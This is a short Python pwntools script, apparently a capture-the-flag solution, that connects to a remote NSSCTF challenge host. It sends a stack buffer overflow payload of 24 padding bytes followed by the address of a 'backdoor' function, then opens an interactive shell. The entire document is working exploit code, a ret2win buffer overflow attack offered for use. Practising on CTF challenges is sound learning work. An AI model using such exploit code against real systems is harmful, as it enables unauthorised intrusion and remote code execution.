from pwn import *
context(log_level = 'debug')

# backdoor	.text	00000000004006E6	00000015	00000008		R	.	.	.	.	.	B	.	.	.

q = remote("node4.anna.nssctf.cn", "27207")

payload = flat(b'a' * (0x10 + 0x8), p64(0x4006E6))
q.sendline(str(len(payload)).encode())
q.sendline(payload)
q.interactive()
q.recvall()